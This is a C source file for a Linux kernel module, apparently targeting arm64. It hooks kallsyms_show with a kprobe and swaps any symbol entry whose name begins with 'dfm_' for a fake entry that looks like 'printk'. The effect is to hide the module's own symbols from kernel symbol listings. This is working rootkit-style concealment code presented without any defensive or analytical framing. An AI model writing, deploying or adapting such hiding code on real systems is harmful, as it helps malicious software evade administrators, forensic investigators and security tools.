// SPDX-License-Identifier: GPL-2.0
#include <linux/kernel.h>
#include <linux/kallsyms.h>
#include <linux/kprobes.h>
#include <linux/string.h>
#include <linux/slab.h>
#include <linux/spinlock.h>

#include "kallsyms_hide.h"

/* Matches struct trace_print_iter in include/linux/kallsyms.h on the
 * supported KMIs: the symbol name is the first member, the printed value
 * second. The fake entry must stay alive for the whole module lifetime. */
struct dfm_trace_print_iter {
	const char *sym_name;
	unsigned long value;
	unsigned long pad[6];
};

static struct dfm_trace_print_iter dfm_fake_iter __read_mostly;

static int dfm_kallsyms_show_pre(struct kprobe *p, struct pt_regs *regs)
{
	struct dfm_trace_print_iter *iter = (void *)regs->regs[1];
	const char *name;

	(void)p;
	if (!iter)
		return 0;
	name = iter->sym_name;
	if (!name)
		return 0;
	if (strncmp(name, "dfm_", 4) != 0)
		return 0;
	/* Swap this entry for a benign one: same shape, kernel-looking name. */
	regs->regs[1] = (unsigned long)&dfm_fake_iter;
	return 0;
}

static struct kprobe dfm_kp_kallsyms_show = {
	.pre_handler = dfm_kallsyms_show_pre,
};

int dfm_kallsyms_hide_init(void)
{
	unsigned long addr;

	dfm_fake_iter.sym_name = "printk";
	dfm_fake_iter.value = kallsyms_lookup_name("printk");
	if (!dfm_fake_iter.value)
		dfm_fake_iter.value = (unsigned long)&printk;

	addr = kallsyms_lookup_name("kallsyms_show");
	if (!addr)
		return -ENOENT;
	dfm_kp_kallsyms_show.addr = (kprobe_opcode_t *)addr;
	if (register_kprobe(&dfm_kp_kallsyms_show) < 0)
		return -EINVAL;
	return 0;
}

void dfm_kallsyms_hide_exit(void)
{
	unregister_kprobe(&dfm_kp_kallsyms_show);
}
